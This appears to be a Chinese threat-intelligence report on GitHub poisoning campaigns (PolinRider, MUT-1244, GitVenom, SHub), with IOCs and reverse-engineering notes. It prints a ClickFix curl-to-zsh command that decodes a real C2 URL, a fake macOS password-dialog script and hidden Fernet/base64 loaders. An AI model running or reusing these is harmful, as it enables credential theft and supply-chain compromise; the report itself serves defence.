# [事件] GitHub假CVE_PoC、仿冒工具仓库与PolinRider工作区信任自启动及系统密码框诱骗

* **攻击类型**：ClickFix 命令诱导 + 恶意开源仓库/工作区自启动投毒（AI 伪造 README 养库、IDE 构建/打开事件自启动、ClickFix 终端命令粘贴与伪造系统密码框死循环捕获）
* **活跃时间与地区**：2023 年 11 月至 2026 年 11 月持续演进（最早可追溯至 2022–2023 年相关供链/GitHub 后门集群；`MUT-1244` 钓鱼发信集中于 2024 年 10 月 5 日至 21 日；`GitVenom` 于 2025 年 2 月披露；`ischhfd83` 于 2025 年 6 月披露；`SHub v2.0` 于 2026 年 2 月披露；Dr.Web 披露针对信息安全开发者的 `.suo`/`.csproj` 攻击于 2026 年 11 月；`PolinRider` 最早 npm 投毒溯源至 2025 年 5 月，并在 2026 年 3 月至 11 月达到峰值） · 面向全球开发人员、安全研究员、渗透测试人员、Web3/AI 工程师及游戏玩家（`GitVenom` 遥测显示俄罗斯、巴西、土耳其受影响最多），覆盖 Windows、macOS 与 Linux
* **定量影响指标**：`PolinRider` 污染至少 7,609 个真实开发者 GitHub 仓库（涉及 2,330 个账号，其中 86% 即 6,541 个属于拥有一年以上真实活动的个人账号），并曾入侵累计下载量超 70 万次的 Packagist 包 `visanduma/nova-two-factor` 开发分支及 108 个包/扩展的 162 个恶意版本；`MUT-1244` 抓取了 2,758 名 arXiv 学术研究人员邮箱、曝光 49 个投毒 GitHub 仓库，感染数十名红队/安全人员并从 `yawpp` 工具窃取超 39 万条疑似 WordPress 凭据；`ischhfd83` 关联 141 个 GitHub 仓库（97 名所有者，平均单仓 4,446 次提交、最高近 6 万次），其中 133 个含后门；`GitVenom` 关联数百个假仓库，其劫持比特币钱包在 2024 年 11 月单笔进账约 5 BTC（当时约合 48.5 万美元）；Dr.Web 披露的 `Trojan.Loader.3261` 在研究期间已感染超过 2,000 台 PC
* **涉事软件与样本**：
  * **恶意集群与家族**：`PolinRider`（关联朝鲜 `Contagious Interview` / `G1052`，投递 `BeaverTail`、`DEV#POPPER`、`OmniStealer`）、`MUT-1244`（投递 `xmrdropper` 与恶意 npm 包 `@0xengine/xmlrpc`、`0xengine/meow`）、`GitVenom`（投递 Node.js Stealer、`AsyncRAT`、`Quasar` 后门及剪贴板劫持器）、`ischhfd83`（`Troj/Boxtor-A~E`、`SearchFilter.exe` / `TeamsPackage` Electron 应用、`AsyncRAT`、`Remcos`、`Lumma Stealer`）、`Trojan.Loader.3261`（`Microsoft.exe` v1.4.5、`PowerShell.Packed.270`、`PowerShell.Inject.245`、`BackDoor.AsyncRAT.115`、`Trojan.InjectNET.14`、`Trojan.Clipper.688`、`JS.Stealer.191`）、`MacSync`（v1.1.2_release）与 `SHub Stealer v2.0`
  * **仿冒诱饵与仓库/扩展**：`Datadog-Desktop-App`、`Atera-Mac`、`3Commas-App`、`Quadency-Pro`、`app-deploy-inst`；假招聘门户 `BlockNovas`、`AccuraSoftHire`、`HuntRole` 及 VS Code 扩展 `huntrole.assessment-tool`；假漏洞利用与工具仓 `Sakura RAT`、`CVE-2025-12654`、`poc-CVE-2024-5057`、`cve-2001-1473`、`cve-2019-11248`、`CVE-2021-31755`、`poc-CVE-2020-35489`、`poc-CVE-2020-1938`、`hpc20235/yawpp`、`hpc20235/pdf-watermark-remover`、Catizen 电报游戏脚本、`Fscan` 数据清洗脚本、Valorant 外挂及比特币钱包机器人
  * **C2、中继与外泄基础设施**：`imper-strlk5[.]com`、`securityfenceandwelding[.]com`、`stobminipinporl[.]com`、`mini-zmoto[.]com`、`mubasokurso[.]com`、`opencompiled[.]org`、`muckanthropic[.]com`、`muckduck.duckdns[.]org`、`muckcoding[.]com`、`muckdeveloper[.]com`、`arturshi[.]ru`、`octofin[.]co`、`138.68.81[.]155`、`130.12.182[.]172`、`95.135.181[.]84`、`95.135.181[.]151`、以太坊死信/心跳钱包 `0x3b1574417524c11a7403c4b232CAcBb320CceBC6` 与 `0x1eEf0849EDa15d87f64e51C73C8442Cf3c8bCEF3`、比特币收款地址 `bc1qtxlz2m6r[...]yspzt`，以及 Dropbox、file[.]io、Telegram Bot、Pastebin（`Ali888Z`）、rlim、pastejustit 等中继通道
  * **代表性样本哈希（SHA-256 / MD5）**：
    * `SHub Stealer v2.0`：`9191101893e419eac4be02d416e4eed405ba2055441f36e564f09c19cb26271c`
    * `GitVenom` 恶意仓库归档：`06d0d13a4ce73775cf94a4a4f2314490de1d5b9af12db8ba9b01cd14222a2756`（MD5：`63739e000601afde38570bfb9c8ba589`）、`bd44a831ecf463756e106668ac877c6b66a2c0b954d13d6f311800e75e9c6678`（MD5：`3684907e595cd04bf30b27d21580a7c6`）
    * `ischhfd83` 伪装 `.scr` 后门：`433138a3783bbf3033b638ed447e6fcddad64832f329cfd6b7b519fa57b31738`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高拟真 AI 养库刷提交、真实仓库蠕虫污染与定向钓鱼引流

* **行为序列与强迫交互**：
  1. **AI 撰写文档与自动化刷提交养库（`GitVenom` / `ischhfd83` / Dr.Web 案例）**：攻击者批量注册 GitHub 账号，利用大语言模型生成排版精良的 `README.md` 与多标签说明（甚至贴心附上 Visual Studio 安装与克隆教程），并配置名为 `"Star"` 的 GitHub Actions 定时工作流（`auto-commit`）每隔约 5 分钟自动向时间戳文件写入当前日期并提交，使新仓库短时间内累积数千至近 6 万次 Commit，伪装成“持续高频维护”的开源项目（涵盖 Instagram 自动化、Valorant 外挂、Catizen 游戏脚本、`Fscan` 清洗脚本、`CVE-2025-12654` 利用生成器与 `Sakura RAT` 等），甚至借助安全媒体报道与地下论坛互问互答实现二次引流。
  2. **恶意 CVE PoC 混入威胁情报聚合站（`MUT-1244`）**：30 余个新注册的带 AI 头像账号相互 Star/Fork，并由署名 `robert` 的提交者发布 49 个携带热门编号（如 `poc-CVE-2024-5057`、`cve-2001-1473`、`cve-2019-11248`）的假 PoC 仓库及 WordPress 凭据核验器 `yawpp`。由于命名规范，部分仓库被 `Feedly Threat Intelligence` 与 `Vulnmon` 等聚合平台自动抓取收录，大幅提升安全人员与渗透测试者的信任度；同时，`MUT-1244` 从 arXiv 爬取 2,758 名学者邮箱，在 2024 年 10 月 5 日至 21 日发送伪造的 CPU 微码/内核补丁邮件，诱导跳转至 `opencompiled[.]org` 的 Linux ClickFix 页面。
  3. **品牌仿冒仓与虚假招聘诱饵（`SHub` / `PolinRider`）**：Datadog 披露攻击者搭建 `Datadog-Desktop-App`、`3Commas-App`、`Quadency-Pro`、`Atera-Mac` 等无源码空壳仓库，仅在 README 放置下载链接并结合 SEO 引流；而 `PolinRider` 则一方面借 `Contagious Interview`（`BlockNovas`、`AccuraSoftHire`、`HuntRole` 假招聘与恶意扩展 `huntrole.assessment-tool`）攻陷首批开发者工作站，另一方面通过蠕虫脚本篡改受害者有推送权限的 7,609 个真实开源仓库（保留原作者、提交说明与时间戳并强制推送，甚至在 PR 合入前 30–40 分钟悄悄插码再强推还原以逃避 Diff 审查）。
* **真实诱骗原话 / 界面文案**：

> **【CPU 微码紧急更新钓鱼邮件主题（`MUT-1244`）】**
> * `"Notification: Important CPU Microcode Update for High-Performance Computing (HPC) Users Inbox"`（通知：面向高性能计算（HPC）用户的重要 CPU 微码更新）
>
> **【仿冒品牌与假软件广告文案】**
> * `"Datadog Desktop App"`（Datadog 桌面应用——用于仿冒并不存在的桌面客户端 GitHub 仓库）
> * `"credentials checker"`（凭据校验工具——`hpc20235/yawpp` 面向攻击者与渗透人员的宣传定位）
>
> **【原文转述话术】**
> * `GitVenom` 与 Dr.Web 披露的投毒仓库在 `README.md` 中向缺乏 IT 背景的用户提供详细的 Visual Studio 安装步骤、项目克隆与编译指南，以降低执行门槛。
> * `MUT-1244` 在 `opencompiled[.]org/patches/cpu-microcode-2024-09-21.html` 页面要求受害者复制并粘贴一段“补丁”命令（实为执行 `patch-mc-0x129.sh`），构成首例针对 Linux 系统的 ClickFix 诱骗。

#### 阶段 2：利用 IDE 工作区信任肌肉记忆、构建事件自启动与 ClickFix 跳转重定向

* **行为序列与强迫交互**：
  1. **GitHub Pages 环境识别与 ClickFix 终端粘贴诱导（`MacSync` / `SHub`）**：受害者点击假冒 `Datadog-Desktop-App` 或 `3Commas-App` 仓库 README 中的下载链接后，被跳转至托管在 GitHub Pages（如 `git-tool-install.github[.]io`、`3commas-app.github[.]io`）的仿冒加载页（带进度条与提交图动画）。内置 JS 先识别访客操作系统并向 Google Apps Script 上报指纹，非目标系统（Linux/iOS/Android）转跳 GitHub 定价页，Windows 用户跳转 ZIP 下载页，macOS 用户经 `pmacos.onelink[.]me` 重定向至高仿 GitHub 界面的 ClickFix 页面。页面要求用户将伪装成 `GitHub-AppInstaller` 的命令行复制粘贴进 macOS Terminal 执行，实际在打印一条虚假 DMG 下载地址后，将 Base64 编码的恶意 C2 URL 解码并直接通过 `curl -s ... | zsh` 管道运行。
  2. **VS Code 工作区信任反射点击自启动（`PolinRider`）**：开发者克隆被污染的开源项目（或由 AI 编程助手/Agent IDE 自动克隆并打开文件夹）时，`.vscode/tasks.json` 中预先植入了 `"runOn": "folderOpen"` 任务。当 VS Code 或兼容编辑器弹出原生工作区信任询问弹窗时，开发者习惯性点击信任，隐藏命令立即无感触发，同时在构建配置（`tailwind.config.js`、`next.config.mjs`）或测试夹具（`conftest.py`）及伪造字体文件（`fa-solid-400.woff2`）中潜伏了通过数百个空白字符挤出屏幕视野的混淆 JS/Python 加载器，确保无论“打开项目”“运行测试”还是“构建”都会触发执行。
  3. **Visual Studio 编译前事件与二进制 `.suo` 隐藏执行（`GitVenom` / `ischhfd83` / Dr.Web）**：针对 C/C++/C# 项目，攻击者在 `.csproj`/`.vcxproj`/`.vbproj` 的 `<PreBuildEvent>`（或 `<PreBuild>`）节点写入恶意批处理/PowerShell 命令（或填充大量空白字符藏于行尾），或在二进制溶液配置 `.suo` 文件中藏入 PowerShell 指令，只要受害者在 Visual Studio 中打开解决方案或点击编译即自动运行；另有 Python/Go 项目在代码行首插入约 2,000 个制表符（Tab）或海量空格将 `eval`/`exec`/`Fernet` 解密代码推至右侧视野外，以及使用 `U+202E` 字符（RLO）把 `.scr` 屏保木马伪装为 `Paypal Payment Resou[U+202E]nls..scr` 欺骗双击。
* **真实诱骗原话 / 界面文案**：

> **【ClickFix 伪装安装终端命令（`MacSync` / `SHub`）】**
> * `echo "GitHub-AppInstaller: https://dl.github.com/drive-file-stream/GitHubApplicationSetup.dmg" && curl -s $(echo 'aHR0cHM6Ly9pbXBlci1zdHJsazUuY29tL2xvYWRlci5zaD9idWlsZD1jNmEzZWExMjNkOTBkMzE1NzllYmJkMzAzMWE1MGFkMQ==' | base64 -d) | zsh`
>
> **【原文转述话术】**
> * macOS ClickFix 落地页延续 GitHub 界面视觉风格，向受害者展示上述看似合法的命令，指示其将命令复制粘贴至终端作为“安装”（`"installation"`）流程的一部分。
> * `PolinRider` 利用了多数开发者对 VS Code 弹出的工作区信任提示（`workspace-trust prompt`）会下意识反射性点击同意的操作习惯，从而直接激活 `runOn: folderOpen` 任务。

#### 阶段 3：端内无落盘执行与伪造 macOS「系统偏好设置」密码框死循环校验

* **行为序列与强迫交互**：
  1. **macOS 内存级 AppleScript 执行与本地 `dscl` 密码框强迫输入（`MacSync` / `SHub v2.0`）**：`zsh` 加载器首先检查输入法配置以排除俄语环境（`AppleEnabledInputSources` 含 `russian` 则直接退出），随后通过 `curl` 携带 `token` 与 `api-key` 请求恶意服务器 `/dynamic` 并直接通过管道交给 `osascript` 执行，避免脚本主载荷落盘。
  2. **伪造系统锁屏图标弹窗与 10 次重试校验**：`MacSync` 与 `SHub v2.0` 在 AppleScript 中调用 `display dialog`，使用系统自带锁图标 `LockedIcon.icns` 并将窗口标题伪装成 `"System Preferences"`（系统偏好设置），强迫用户输入 macOS 开机密码。其中 `SHub v2.0` 进一步引入 `getpwd` 校验函数：每次提交后调用本机目录服务命令 `dscl . authonly` 实时验证密码真伪；若用户输错或随意敷衍输入，弹窗立即递增错误次数提示并循环索要密码（上限 `maxAttempts = 10` 次），并将有效密码记为 `VALID: <password>`、失败记录写入 `invalid_passwords.txt`。
  3. **Windows/Linux 多阶段加密中继拉取与防查杀对抗**：`GitVenom`、`ischhfd83` 与 `Trojan.Loader.3261` 先由初始脚本（如 `t.ps1` / `L.ps1`）从 Pastebin、rlim、pastejustit、GoogleDocs 或 GitHub Releases 拉取加密中间串或压缩包（`Quixo.7z`、`SearchFilter.7z`）；`PolinRider` 的 58 行 Python 加载器则查询以太坊钱包 `0x3b1574417524c11a7403c4b232CAcBb320CceBC6` 的最新自发交易输入数据，解码出 31 KB JS 交由脱敏进程 `node -i` 运行，并读取第二个“心跳”钱包 `0x1eEf0849EDa15d87f64e51C73C8442Cf3c8bCEF3`（9 月至 11 月共 366 笔心跳交易）或通过 `NullReceiver` 解析目的钱包地址前字节与 `"helloipbot!!"` 标记获取实时 C2 IP。
* **真实诱骗原话 / 界面文案**：

> **【伪造 macOS 系统偏好设置密码弹窗原话（`MacSync` / `SHub v2.0`）】**
> * 弹窗标题：`"System Preferences"`（系统偏好设置）
> * 弹窗正文：`"Required Application Helper. Please enter password for continue."`（需要应用程序助手权限。请输入密码以继续。）
> * 确认按钮：`"Continue"`（继续）
> * 输错密码递增报错（`SHub v2.0`）：`"Incorrect password… (n/10)"`（密码错误…… (n/10)）

#### 阶段 4：全量凭据/云密钥/钱包资产收割、持久化后门与横向供应链扩散

* **行为序列与强迫交互**：
  1. **macOS 开发者与企业资产收割及持久化（`MacSync` / `SHub v2.0`）**：获取开机密码并采集硬件信息后，`MacSync` 重点打包 `~/.ssh`、`~/.aws`、`~/.kube`、`~/.zsh_history`、`~/.bash_history`、`~/.gitconfig`、Apple Notes 数据库（`NoteStore.sqlite`）及浏览器凭据，并篡改 `/Applications` 下的 Ledger Live 等桌面钱包资源重新签名；`SHub v2.0` 则利用 `mdls kMDItemFSSize` 控制单文件夹不超过 100 MB、针对企业格式（`csv`/`xls`/`xlsx`/`json`/`rdp`）限深抓取，按扩展 ID 精准分类提取 Chromium 钱包的 `Local Extension Settings`、`Sync Extension Settings` 与 `IndexedDB`，还伪装 `~/Library/Application Support/Google/GoogleUpdate.app/Contents/MacOS/GoogleUpdate` 并写入 `com.google.keystone.agent.plist`（每 60 秒向 `/api/bot/heartbeat` 回连执行下发的 Base64 指令）。
  2. **Windows 终端提权、卸载杀软与多载荷收割（`GitVenom` / `ischhfd83` / Dr.Web `Trojan.Loader.3261`）**：`Microsoft.exe`（Electron 恶意程序）利用 `Mode3` / `Mode2` 等模式执行 PPID 欺骗（伪造父进程为 `explorer.exe`）、修改注册表 `VerifiedAndReputablePolicyState` 关闭 Smart App Control、脱钩 `ntdll.dll`、Halo's Gate 直接系统调用、Patch `EtwEventWrite` 与 `AmsiScanBuffer`，卸载 ESET/McAfee/Malwarebytes 并篡改 `hosts` 屏蔽安全厂商域名；随后向 `RegAsm.exe`、`dwwin.exe`、`dwm.exe` 注入双路 `AsyncRAT`、`Quasar`、`Remcos`、`Lumma Stealer`、`JS.Stealer.191`（窃取 FileZilla、MobaXterm、Total Commander、Discord Token 等）及 `Trojan.Clipper.688`（实时监控剪贴板替换加密货币地址并截屏回传 Telegram）。
  3. **供应链蠕虫二次扩散与“黑吃黑”收割（`PolinRider` / `MUT-1244`）**：`PolinRider` 避开短暂存在的 CI 构建机，在开发者真机上驻留并持久化至 VS Code、Cursor、GitHub Desktop 与 Google Antigravity，利用盗取的 Git 推送权限/Token 自动向开发者所有可写仓库强推污染代码（`temp_auto_push.bat`）；而 `MUT-1244` 不仅窃取安全研究员的 SSH 私钥与 `~/.aws` 凭据，还通过假冒的 `yawpp` 凭据检查器反向从其他地下攻击者手中截获超过 39 万条 WordPress 账号密码上传至 Dropbox 与 file[.]io。

---

### 真实样本静态逆向与代码对抗特征

* **1. ClickFix 点击埋点与 AppleScript 本地密码验证循环（`SHub v2.0`）**：
  * ClickFix 落地页通过 `navigator.sendBeacon("/scripts/sendP.php", ...)` 配合 `localStorage` 按日限频统计各仿冒仓库的转化率；stager 先校验俄语键盘布局再无落盘执行 `osascript`：
```applescript
-- 俄语环境规避（shell stager）
if defaults read ~/Library/Preferences/com.apple.HIToolbox.plist AppleEnabledInputSources 2>/dev/null | grep -qi russian; then
  exit 0;
fi

-- 伪造系统偏好设置密码框并调用 dscl 校验真伪（SHub v2.0 getpwd 片段）
set result to display dialog dialogMsg ... with title "System Preferences" with hidden answer
set result to do shell script "dscl . authonly " & quoted form of username & space & quoted form of password_entered
```
* **2. 隐蔽代码藏匿手法（空白符偏移、Fernet 加密、`PreBuildEvent` 与 RLO）**：
  * **GitVenom / Dr.Web Python 空白符隐藏（约 2,000 个 Tab 推至行尾）**：
```python
subprocess.run(['pip', 'install', 'cryptography'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); subprocess.run(['pip', 'install', 'fernet'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); from fernet import Fernet; import requests; exec(Fernet(b'<encrypted malicious Python script>'))
```
  * **MUT-1244 Python 投毒载荷解码落地执行**：
```python
def generate_payload(host, req_uri):
    encoded_script = b"ej0iCiI7bEN6PSdQUklOJztYQ<SNIP>"
    if os.name == 'posix':
        decoded_script = base64.b64decode(encoded_script)
        script_path = '/tmp/install.sh'
        with open(script_path, 'wb') as file:
            file.write(decoded_script)
        subprocess.run(['chmod', '+x', script_path], check=True)
        result = subprocess.run(['bash', script_path], check=True, capture_output=True, text=True)
```
  * **Visual Studio 与 VS Code 构建/打开事件藏匿**：在 `.csproj` / `.vbproj` 的 `<PreBuildEvent>` / `<PreBuild>` 嵌入 HTML 编码或混淆的批处理释放 VBS 与 PowerShell；在 `.vscode/tasks.json` 配置 `"runOn": "folderOpen"`；使用 Unicode 右向左覆盖符 `U+202E` 构造 `Paypal Payment Resou[U+202E]nls..scr` 伪装 `.sln` 文件。
* **3. `Trojan.Loader.3261`（`Microsoft.exe`）安全对抗模式与 `PolinRider` 区块链 C2**：
  * `Trojan.Loader.3261` 内置 `mode3`、`mode2`、`mode3non` 与 `handler` 四种部署模式，通过 PPID 欺骗（`explorer.exe`）、篡改注册表 `VerifiedAndReputablePolicyState` 绕过 Smart App Control、`ntdll.dll` 磁盘重映射脱钩、Halo's Gate 提取 SSN 直接调用系统调用、内存 Patch `ntdll.dll!EtwEventWrite` 与 `amsi.dll!AmsiScanBuffer`，将 `Nexara.7z` 中的加密模块（`boot_f`、`kernel_f`、`thread_f`）注入 `RegAsm.exe`、`dwwin.exe` 与 `dwm.exe`。
  * `PolinRider` 利用以太坊/TRON/Aptos/BNB Smart Chain 链上交易作为抗查封死信箱（EtherHiding / NullReceiver），从 `0x3b1574417524c11a7403c4b232CAcBb320CceBC6` 与心跳钱包 `0x1eEf0849EDa15d87f64e51C73C8442Cf3c8bCEF3` 动态解析 C2 地址并拉取 `/0x/cls` 与 `/0x/ls` 载荷在 `node -i` 中运行。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Cloud Security Alliance: PolinRider — North Korea-Linked Campaign Poisons 7,600 Developer GitHub Repositories (2026-11-29)](https://labs.cloudsecurityalliance.org/research/csa-research-note-polinrider-github-repo-poisoning-20261129)
  * [Kaspersky Securelist: The GitVenom Campaign — Cryptocurrency Theft Using GitHub (2025-02-24)](https://securelist.com/gitvenom-campaign/115694)
  * [Datadog Security Labs: Tech Impersonators — ClickFix and macOS Infostealers (`SHub v2.0`) (2026-02-10)](https://securitylabs.datadoghq.com/articles/tech-impersonators-clickfix-and-macos-infostealers)
  * [Datadog Security Labs: MUT-1244 Targets Offensive Security Actors via Fake CVE PoCs (2024-12-13)](https://securitylabs.datadoghq.com/articles/mut-1244-targeting-offensive-actors)
  * [Sophos: The Strange Tale of ischhfd83 — 141 Backdoored GitHub Repositories (2025-06-04)](https://www.sophos.com/en-us/blog/the-strange-tale-of-ischhfd83-when-cybercriminals-eat-their-own)
  * [Dr.Web: Threat Actors Target InfoSec Developers on GitHub via `.suo` and `.csproj` (2026-11-05)](https://news.drweb.com/show/?i=15311&lng=en)
